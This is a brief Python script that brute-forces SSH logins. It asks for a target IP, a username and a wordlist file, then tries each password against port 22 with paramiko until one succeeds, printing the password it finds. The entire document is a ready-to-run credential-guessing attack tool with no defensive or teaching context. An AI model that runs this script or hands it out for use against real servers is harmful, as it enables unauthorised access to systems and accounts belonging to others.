import paramiko
import socket
import sys

target = input("Enter target IP: ")
username = input("Enter username: ")
password_file = input("Enter password file: ")

def ssh_connect(password):
    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())

    try:
        ssh.connect(target, port=22, username=username, password=password, timeout=3)
        print(f"[+] Password Found: {password}")
        return True
    except paramiko.AuthenticationException:
        print(f"[-] Wrong password: {password}")
    except socket.error:
        print("[!] Connection error")
        sys.exit()

    return False


with open(password_file, "r") as file:
    for line in file:
        password = line.strip()
        if ssh_connect(password):
            print("[✔] Brute force completed!")
            break